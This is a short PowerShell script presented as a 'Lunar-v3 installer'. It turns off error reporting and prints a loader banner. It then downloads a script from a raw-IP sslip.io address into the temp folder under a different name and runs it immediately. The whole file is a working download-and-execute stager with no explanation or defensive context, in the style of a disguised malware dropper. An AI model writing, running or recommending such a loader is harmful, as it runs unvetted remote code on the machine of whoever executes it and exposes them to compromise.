# Lunar-v3 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Lunar-v3 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Lunar-v3.ps1' -OutFile $p
& $p
